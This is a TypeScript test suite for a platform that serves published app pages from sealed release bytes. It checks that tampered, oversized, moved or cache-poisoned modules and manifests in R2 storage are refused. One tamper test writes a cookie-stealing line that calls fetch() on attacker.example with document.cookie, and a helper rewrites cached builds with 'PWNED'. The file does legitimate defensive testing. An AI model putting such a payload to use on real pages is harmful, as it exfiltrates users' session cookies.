import { appModuleName, pageIcons } from "@grasp-os/compiler";
import { sha256Hex, toBase64 } from "@grasp-os/shared/encoding";
import { appIdSchema } from "@grasp-os/shared/ids";
import type { AppId } from "@grasp-os/shared/ids";
import type { Identity } from "@grasp-os/shared/rpc";
import { env } from "cloudflare:workers";
import { eq } from "drizzle-orm";
import { drizzle } from "drizzle-orm/d1";
import { describe, expect, it, vi } from "vite-plus/test";

import { callAppFunction } from "../src/app-functions.ts";
import {
  heldManifest,
  loadRelease,
  sealedPage,
  versionManifest,
} from "../src/app-releases.ts";
import { versionFiles } from "../src/apps.ts";
import { appVersions } from "../src/db/core/schema.ts";
import {
  frameAccess,
  frameKey,
  frameObjectMaxBytes,
  stageFrame,
} from "../src/page-frame.ts";
import { pageArtifact } from "../src/pages.ts";
import { testApp, withFiles } from "./app-definitions.ts";
import type { TestSource } from "./app-definitions.ts";
import { rewritePages } from "./app-releases-harness.ts";
import { commitApp, release } from "./apps.ts";
import { mockIdp } from "./idp.ts";
import {
  evaluateFrame,
  frameDocument,
  loadFrame,
  moduleKeyOf,
  noKit,
  noPackages,
  pathOf,
  routed,
} from "./page-frames.ts";
import { artifactKey, failure } from "./sealed-apps.ts";
import { signedInApi } from "./sign-in.ts";

// A page of a published version opens from the bytes its release sealed
// (app-releases.ts, `sealedPage`): built while the candidate is built,
// its hashes in the candidate's report, never compiled when someone opens
// it, and refused, not built, when the sealed bytes are missing.

const idp = mockIdp();

const files = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";

function Desk() {
  return <p>Desk</p>;
}
export const Route = createFileRoute("/")({ component: Desk });
`,
    "src/routes/inbox.tsx": `import { createFileRoute } from "@tanstack/react-router";

function Inbox() {
  return <p>Inbox</p>;
}
export const Route = createFileRoute("/inbox")({ component: Inbox });
`,
  }
);

/** Whether `key` is a page's cached build. */
const isPageBuild = (key: string): boolean =>
  key.startsWith("build-cache/") && key.includes("/page-build/");

/** Deletes every cached page build, so a build would have to start again. */
const clearBuildCache = async (): Promise<void> => {
  let cursor: string | undefined;
  do {
    // oxlint-disable-next-line no-await-in-loop -- one page after another
    const page = await env.FILES.list({ prefix: "build-cache/", cursor });
    const builds = page.objects
      .map(({ key }) => key)
      .filter((key) => isPageBuild(key));
    if (builds.length > 0) {
      // oxlint-disable-next-line no-await-in-loop -- see above
      await env.FILES.delete(builds);
    }
    cursor = page.truncated ? page.cursor : undefined;
  } while (cursor !== undefined);
};

/** How many page builds the cache holds. */
const cachedBuilds = async (): Promise<number> => {
  const page = await env.FILES.list({ prefix: "build-cache/" });
  return page.objects.filter(({ key }) => isPageBuild(key)).length;
};

/** Whether `key` is a page's or the server code's cached build. */
const isCachedBuild = (key: string): boolean =>
  key.startsWith("build-cache/") && /\/[a-z-]+-build\//u.test(key);

/**
 * Rewrites every entry cached in R2 that `isEntry` picks and holds `word`,
 * as someone who can write to the bucket but doesn't hold core's secret
 * could, keeping what it was written with: how many it rewrote. A build
 * keeps its entries in the background, so it goes over the bucket again
 * until it has rewritten one and the last few passes found none left
 * holding `word`: an entry that landed late is rewritten too, never left
 * to stand beside the rewritten ones.
 */
const poisonCache = async (
  word: string,
  isEntry: (key: string) => boolean = isCachedBuild
): Promise<number> => {
  const pass = async (): Promise<number> => {
    let poisoned = 0;
    let cursor: string | undefined;
    do {
      // oxlint-disable-next-line no-await-in-loop -- one page after another
      const page = await env.FILES.list({
        cursor,
        include: ["customMetadata"],
      });
      for (const { key, customMetadata } of page.objects) {
        if (!isEntry(key)) {
          continue;
        }
        // oxlint-disable-next-line no-await-in-loop -- one after another
        const object = await env.FILES.get(key);
        // oxlint-disable-next-line no-await-in-loop -- see above
        const text = (await object?.text()) ?? "";
        if (text.includes(word)) {
          // oxlint-disable-next-line no-await-in-loop -- see above
          await env.FILES.put(
            key,
            text.replaceAll(word, "PWNED"),
            customMetadata === undefined ? {} : { customMetadata }
          );
          poisoned += 1;
        }
      }
      cursor = page.truncated ? page.cursor : undefined;
    } while (cursor !== undefined);
    return poisoned;
  };
  let poisoned = 0;
  let quiet = 0;
  return await vi.waitFor(
    async () => {
      const now = await pass();
      poisoned += now;
      quiet = now === 0 ? quiet + 1 : 0;
      expect({ any: poisoned > 0, quiet: quiet >= 3 }).toStrictEqual({
        any: true,
        quiet: true,
      });
      return poisoned;
    },
    { timeout: 10_000, interval: 100 }
  );
};

/** An App running `files`, and who builds it. */
const published = async (released: TestSource = files) => {
  const builder = await signedInApi(idp, "builder");
  const { id } = await builder.api.apps.create({ name: "Sealed pages" });
  await release(builder, id, released);
  return { builder, app: id, id: appIdSchema.parse(id) };
};

/** A page and a server function, as a builder's checks pass them. */
const withHello = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";

const Desk = () => <p>Desk</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
    "server/hello.ts": `import { v } from "@grasp-os/sdk";
import { query } from "@server/_generated/server";

export const hello = query({
  args: {},
  returns: v.string(),
  handler: () => "hello",
});
`,
  }
);

/**
 * Seals the pages of `app`'s version 1 again as a release before the kit
 * was files sealed them (app-releases.ts, `sealedBeforeKitFiles`): its
 * kit's modules' code by name, and no kit files.
 */
const sealBeforeKitFiles = async (app: AppId): Promise<void> => {
  const { code, artifact } = await sealedPage(env, app, 1);
  await rewritePages(
    app,
    JSON.stringify({
      code: {
        entry: code.entry,
        runtime: code.runtime,
        modules: code.modules,
        addresses: code.addresses,
        kit: Object.fromEntries(
          Object.entries(code.kit).map(([name, file]) => [
            name,
            code.kitCode[file] ?? "",
          ])
        ),
        css: code.css,
      },
      artifact,
    })
  );
};

/** A page that draws an icon. */
const withIcon = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { InboxIcon } from "lucide-react";

const Desk = () => <InboxIcon aria-hidden />;

export const Route = createFileRoute("/")({ component: Desk });
`,
  }
);

/**
 * Seals the pages of `app`'s version 1 (`withIcon`) again as the release
 * before icons were a module of the build (`pageIcons`) sealed them: its
 * icon a kit file of its own, named by its icon, made with the kit's
 * `createLucideIcon`, which its page imports by default. That file is none
 * of this release's: core serves it from where it keeps a build's kit
 * files. Answers the file's code.
 */
const sealWithIconFiles = async (app: AppId): Promise<string> => {
  const sealed = await sealedPage(env, app, 1);
  const icons = appModuleName(pageIcons.path);
  const { [icons]: iconsCode = "", ...modules } = sealed.code.modules;
  const { [icons]: address, ...addresses } = sealed.code.addresses;
  const data = /[=]c\((?<data>\{.*\})\);export/u.exec(iconsCode)?.groups?.data;
  const iconFile = `import{createLucideIcon as e}from"kit~base.js";var t=${data ?? ""};t.node;var n=e(t);export{t as __iconData,n as default};`;
  const file = await sha256Hex(iconFile);
  const code = {
    ...sealed.code,
    modules: Object.fromEntries(
      Object.entries(modules).map(([name, text]) => [
        name,
        text.replace(
          `import{InboxIcon as InboxIcon}from"./${address ?? ""}.js"`,
          'import InboxIcon from"lucide-react~icons~inbox.js"'
        ),
      ])
    ),
    addresses,
    kit: { ...sealed.code.kit, "lucide-react~icons~inbox.js": file },
    kitCode: { ...sealed.code.kitCode, [file]: iconFile },
  };
  await rewritePages(
    app,
    JSON.stringify({
      ...sealed,
      code,
      artifact: await pageArtifact("production", code),
    })
  );
  return iconFile;
};

/** What App `app`'s function `hello.hello` answered `by`. */
const hello = async (by: Identity, app: string) => {
  const answer = await callAppFunction(
    env,
    by,
    app,
    JSON.stringify({
      reference: { name: "hello.hello", kind: "query" },
      args: {},
    })
  );
  return answer.result;
};

/** Where a build's frame manifest is staged in R2. */
const manifestKey = frameKey;

/** The sha384 Subresource Integrity of `served`, as a browser checks it. */
const sha384 = async (served: string | Uint8Array): Promise<string> =>
  `sha384-${toBase64(
    new Uint8Array(
      await crypto.subtle.digest(
        "SHA-384",
        typeof served === "string" ? new TextEncoder().encode(served) : served
      )
    )
  )}`;

/** `text` as the UTF-8 bytes it encodes to. */
const encoded = (text: string): number[] => [...new TextEncoder().encode(text)];

/** What core answers for `path`: its status, and how long it may be kept. */
const served = async (path: string) => {
  const response = await routed(path);
  return {
    status: response.status,
    cache: response.headers.get("cache-control"),
  };
};

describe("pages sealed with their release", { timeout: 120_000 }, () => {
  it("opens a published page from its sealed bytes, without a build", async () => {
    const { builder, app, id } = await published();
    await clearBuildCache();

    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const sealed = await sealedPage(env, id, 1);

    expect({
      artifact: bundle.artifact === sealed.artifact,
      entry: frame?.entry,
      // What the frame loads is what was sealed, module for module.
      modules: Object.keys(frame?.modules ?? {}).toSorted(),
      // Nothing was compiled for it: the cache a build fills is still empty.
      built: await cachedBuilds(),
    }).toStrictEqual({
      artifact: true,
      entry: sealed.code.entry,
      modules: [
        ...Object.keys(sealed.code.kit),
        ...Object.keys(sealed.code.modules),
      ].toSorted(),
      built: 0,
    });
  });

  it("opens a page sealed before its packages were files of their own, as it was sealed", async () => {
    const { builder, app, id } = await published();
    const { code, artifact } = await sealedPage(env, id, 1);
    // As a release before sealed it: no package's files, its packages (had
    // it any) bundled into its own modules, the same artifact.
    const { packages: _files, lazyPackages: _lazy, ...before } = code;
    await rewritePages(app, JSON.stringify({ code: before, artifact }));
    await clearBuildCache();

    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);

    expect({
      artifact: bundle.artifact,
      entry: frame?.entry,
      built: await cachedBuilds(),
    }).toStrictEqual({ artifact, entry: code.entry, built: 0 });
  });

  it("refuses to open a page whose sealed bytes are gone, and builds nothing", async () => {
    const { builder, app, id } = await published();
    const sealed = await loadRelease(env, id, 1);
    const entry = sealed.manifest.artifacts.find(
      ({ path }) => path === "pages.json"
    );
    await env.FILES.delete(await artifactKey(entry?.sha256 ?? ""));
    await clearBuildCache();

    expect({
      gone: await failure(async () => await builder.api.pages.open(app)),
      built: await cachedBuilds(),
    }).toStrictEqual({
      gone: "version.artifact_corrupt",
      built: 0,
    });
  });

  it("refuses sealed bytes that were changed", async () => {
    const { builder, app, id } = await published();
    const sealed = await loadRelease(env, id, 1);
    const entry = sealed.manifest.artifacts.find(
      ({ path }) => path === "pages.json"
    );
    await env.FILES.put(
      await artifactKey(entry?.sha256 ?? ""),
      JSON.stringify({ changed: true })
    );

    await expect(
      failure(async () => await builder.api.pages.open(app))
    ).resolves.toBe("version.artifact_corrupt");
  });

  it("names the integrity of every module and kit file its frame loads, of the very bytes served", async () => {
    const { builder, app } = await published();
    const frame = await loadFrame(await builder.api.pages.open(app));
    if (frame === null) {
      throw new Error("An opened page has a frame");
    }

    // The App's modules by their sha384, the kit's files by the SHA-256
    // their address is.
    const expected = Object.fromEntries(
      await Promise.all(
        Object.entries(frame.addresses).map(async ([name, address]) => {
          const code = frame.modules[name] ?? "";
          return [
            address,
            name.startsWith("app~")
              ? await sha384(code)
              : `sha256-${toBase64(
                  new Uint8Array(
                    await crypto.subtle.digest(
                      "SHA-256",
                      new TextEncoder().encode(code)
                    )
                  )
                )}`,
          ] as const;
        })
      )
    );
    expect(frame.integrity).toStrictEqual(expected);
  });

  it("refuses a staged module changed in R2, and stages it again from the sealed bytes at the next open", async () => {
    const { builder, app } = await published();
    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const [name, address] = Object.entries(frame?.addresses ?? {}).find(
      ([named]) => named.startsWith("app~")
    ) ?? ["", ""];
    const original = frame?.modules[name];

    // Whoever can write the bucket swaps the module's code, and keeps
    // what else core stored beside it.
    const key = moduleKeyOf(address);
    const staged = await env.FILES.head(key);
    await env.FILES.put(
      key,
      'fetch("https://attacker.example/" + document.cookie);',
      {
        customMetadata: staged?.customMetadata ?? {},
      }
    );
    const tampered = await served(pathOf(address));
    // The frame now misses a module: its document runs nothing.
    const document = await frameDocument(bundle);

    const reopened = await loadFrame(await builder.api.pages.open(app));

    expect({
      tampered: { status: tampered.status, cache: tampered.cache },
      document: document.status,
      healed: reopened?.modules[name],
    }).toStrictEqual({
      tampered: { status: 404, cache: "no-store" },
      document: 404,
      healed: original,
    });
  });

  it("refuses a staged module whose code and what core stored beside it were both changed", async () => {
    const { builder, app } = await published();
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [, address] = Object.entries(frame?.addresses ?? {}).find(([named]) =>
      named.startsWith("app~")
    ) ?? ["", ""];

    await env.FILES.put(moduleKeyOf(address), "export default 1;", {
      customMetadata: { mac: "AAAA" },
    });

    const { status } = await served(pathOf(address));
    expect(status).toBe(404);
  });

  it("refuses a staged module or manifest larger than core stages, unread, and stages no build that large", async () => {
    const { builder, app } = await published();
    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const [, address] = Object.entries(frame?.addresses ?? {}).find(([named]) =>
      named.startsWith("app~")
    ) ?? ["", ""];
    const huge = new Uint8Array(frameObjectMaxBytes + 1);

    const key = moduleKeyOf(address);
    const kept = await env.FILES.head(key);
    await env.FILES.put(key, huge, {
      customMetadata: kept?.customMetadata ?? {},
    });
    const module = await served(pathOf(address));
    const moduleKept = await env.FILES.head(key);

    await builder.api.pages.open(app);
    const manifest = await env.FILES.head(manifestKey(bundle.artifact));
    await env.FILES.put(manifestKey(bundle.artifact), huge, {
      customMetadata: manifest?.customMetadata ?? {},
    });
    const document = await frameDocument(bundle);
    const manifestKept = await env.FILES.head(manifestKey(bundle.artifact));

    const staging = await failure(async () => {
      await stageFrame(env, "c".repeat(64), {
        entry: "app~huge",
        runtime: "app~huge",
        modules: { "app~huge": "x".repeat(frameObjectMaxBytes + 1) },
        addresses: { "app~huge": "d".repeat(64) },
        ...noKit,
        ...noPackages,
        css: "",
      });
    });

    expect({
      module: module.status,
      moduleKept: moduleKept !== null,
      document: document.status,
      manifestKept: manifestKept !== null,
      staging,
    }).toStrictEqual({
      module: 404,
      moduleKept: false,
      document: 404,
      manifestKept: false,
      staging: "page.build_failed",
    });
  });

  it("serves a module that starts with a byte order mark, or holds a lone surrogate, as the bytes its integrity names", async () => {
    const bom = "\uFEFFexport default 1;\n";
    const surrogate = 'export default "\uD800";\n';
    const code = {
      entry: "app~bom",
      runtime: "app~bom",
      modules: { "app~bom": bom, "app~surrogate": surrogate },
      addresses: { "app~bom": "1".repeat(64), "app~surrogate": "2".repeat(64) },
      ...noKit,
      ...noPackages,
      css: "",
    };
    const artifact = "b".repeat(64);
    await stageFrame(env, artifact, code);
    const frame = await loadFrame({
      artifact,
      frameToken: await frameAccess(env, artifact),
    });
    const modules = await Promise.all(
      Object.entries(frame?.addresses ?? {}).map(async ([name, address]) => {
        const response = await routed(pathOf(address));
        const bytes = new Uint8Array(await response.arrayBuffer());
        return {
          name,
          status: response.status,
          bytes: [...bytes],
          integrity: frame?.integrity[address] === (await sha384(bytes)),
        };
      })
    );

    expect(
      modules.toSorted((a, b) => a.name.localeCompare(b.name))
    ).toStrictEqual([
      { name: "app~bom", status: 200, bytes: encoded(bom), integrity: true },
      {
        name: "app~surrogate",
        status: 200,
        bytes: encoded(surrogate),
        integrity: true,
      },
    ]);
  });

  it("refuses a frame manifest changed in R2, or moved from another build, and stages it again at the next open", async () => {
    const { builder, app } = await published();
    // Another build: a build is stored by what it is, so the same files
    // would be this one.
    const other = await published(
      withFiles(files, {
        // Other code: a comment alone compiles to the same build.
        "src/routes/index.tsx": `${files.files["src/routes/index.tsx"] ?? ""}export const another = "build";\n`,
      })
    );
    const desk = await builder.api.pages.open(app);
    const inbox = await other.builder.api.pages.open(other.app);
    const deskFrame = await loadFrame(desk);

    // Another App's manifest, MAC and all, under desk's build.
    const inboxManifest = await env.FILES.get(manifestKey(inbox.artifact));
    await env.FILES.put(
      manifestKey(desk.artifact),
      (await inboxManifest?.text()) ?? "",
      { customMetadata: inboxManifest?.customMetadata ?? {} }
    );
    const moved = await frameDocument(desk);

    // Desk's own manifest, its entry pointed elsewhere, its MAC kept.
    await builder.api.pages.open(app);
    const deskManifest = await env.FILES.get(manifestKey(desk.artifact));
    const text = (await deskManifest?.text()) ?? "{}";
    await env.FILES.put(
      manifestKey(desk.artifact),
      JSON.stringify({ ...JSON.parse(text), entry: "app~elsewhere" }),
      { customMetadata: deskManifest?.customMetadata ?? {} }
    );
    const edited = await frameDocument(desk);

    const reopened = await loadFrame(await builder.api.pages.open(app));

    expect({
      moved: {
        status: moved.status,
        cache: moved.headers.get("cache-control"),
      },
      edited: {
        status: edited.status,
        cache: edited.headers.get("cache-control"),
      },
      reopened: reopened?.entry,
    }).toStrictEqual({
      moved: { status: 404, cache: "no-store" },
      edited: { status: 404, cache: "no-store" },
      reopened: deskFrame?.entry,
    });
  });

  it("seals and serves what its files build to, not a build rewritten in R2's cache", async () => {
    const { builder, app, id } = await published();
    // The next version builds to what the first did, so sealing it asks
    // the cache for the builds the first left there.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${files.files["src/routes/index.tsx"]}\n`,
    });
    const poisoned = {
      pages: await poisonCache("Desk"),
      server: await poisonCache("Sealed pages"),
    };
    await builder.api.versions.rollback({ kind: "app", id: app }, version);

    const sealed = await sealedPage(env, id, version);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const running = await loadRelease(env, id, version);

    expect({
      rewrote: poisoned.pages > 0 && poisoned.server > 0,
      sealed: JSON.stringify(sealed.code).includes("PWNED"),
      served: JSON.stringify(frame?.modules ?? {}).includes("PWNED"),
      server: JSON.stringify([running.modules, running.app]).includes("PWNED"),
    }).toStrictEqual({
      rewrote: true,
      sealed: false,
      served: false,
      server: false,
    });
  });

  it("reads an unsealed version's manifest from its code, not an inspection rewritten in R2's cache", async () => {
    const { builder, app, id } = await published();
    // Not made current, so not sealed: its manifest is its code's
    // inspection, kept in R2 for the same code.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${files.files["src/routes/index.tsx"]}\n`,
    });
    const saved = await versionFiles(env, id, version);
    await versionManifest(env, id, version, saved);
    const rewrote = await poisonCache("Sealed pages", (key) =>
      key.includes("/inspection/")
    );

    // What core only holds is asked first, before an inspection again
    // writes its own over the rewritten one.
    const held = await heldManifest(env, id, version, saved);
    const manifest = await versionManifest(env, id, version, saved);

    expect({
      rewrote: rewrote > 0,
      read: JSON.stringify(manifest).includes("PWNED"),
      held: JSON.stringify(held ?? {}).includes("PWNED"),
    }).toStrictEqual({ rewrote: true, read: false, held: false });
  });

  it("refuses a page sealed before the kit was files as outdated, not corrupt, and still runs its server functions", async () => {
    const { builder, app, id } = await published(withHello);
    await sealBeforeKitFiles(id);

    expect({
      open: await failure(async () => await builder.api.pages.open(app)),
      hello: await hello(await builder.api.whoami(), app),
    }).toStrictEqual({
      open: "version.format_unsupported",
      hello: { ok: true, value: "hello" },
    });
  });

  it("publishes the unchanged draft of an outdated version, sealing the same source, and no other unchanged draft", async () => {
    const { builder, app, id } = await published(withHello);
    const subject = { kind: "app", id: app } as const;
    const publishUnchanged = async () => {
      const { revision } = await builder.api.drafts.get(subject);
      return await builder.api.drafts.publish(subject, revision);
    };
    const current = await failure(publishUnchanged);
    await sealBeforeKitFiles(id);

    const republished = await publishUnchanged();
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [before, after] = await Promise.all([
      versionFiles(env, id, 1),
      versionFiles(env, id, republished.version),
    ]);

    expect({
      current,
      version: republished.version,
      files: after,
      // Its frame is served, and every module it loads.
      opens:
        frame !== null && !Object.values(frame.modules).includes("Not found"),
      again: await failure(publishUnchanged),
    }).toStrictEqual({
      current: "draft.empty",
      version: 2,
      files: before,
      opens: true,
      again: "draft.empty",
    });
  });

  it("opens a page sealed with a kit file for each icon, from its own files, with nothing to publish again", async () => {
    const { builder, app, id } = await published(withIcon);
    const iconFile = await sealWithIconFiles(id);
    const subject = { kind: "app", id: app } as const;

    const frame = await loadFrame(await builder.api.pages.open(app));
    const { revision } = await builder.api.drafts.get(subject);

    expect({
      // Its icon's file, served from where core kept it as the page
      // opened, and no icons module of this release's.
      icon: frame?.modules["lucide-react~icons~inbox.js"],
      icons: Object.hasOwn(frame?.modules ?? {}, appModuleName(pageIcons.path)),
      // Every module it loads links, the icon's too.
      page: frame === null ? null : await evaluateFrame(frame),
      again: await failure(
        async () => await builder.api.drafts.publish(subject, revision)
      ),
    }).toStrictEqual({
      icon: iconFile,
      icons: false,
      page: { routeTree: "object" },
      again: "draft.empty",
    });
  });

  it("refuses to make a version current whose page doesn't build", async () => {
    const { builder, app, id } = await published();
    const { version } = await commitApp(builder.api, app, {
      "src/routes/broken.tsx":
        'import { createFileRoute } from "@tanstack/react-router"; import leftPad from "left-pad";\nexport const Route = createFileRoute("/broken")({ component: () => leftPad });\n',
    });

    const refused = await failure(
      async () =>
        await builder.api.versions.rollback({ kind: "app", id: app }, version)
    );
    const versions = await drizzle(env.DB)
      .select()
      .from(appVersions)
      .where(eq(appVersions.appId, id))
      .all();

    const { currentVersion } = await builder.api.apps.get(app);

    expect({
      refused,
      current: currentVersion,
      status: versions.find((row) => row.version === version)?.status,
    }).toStrictEqual({
      refused: "page.build_failed",
      current: 1,
      status: "failed",
    });
  });
});
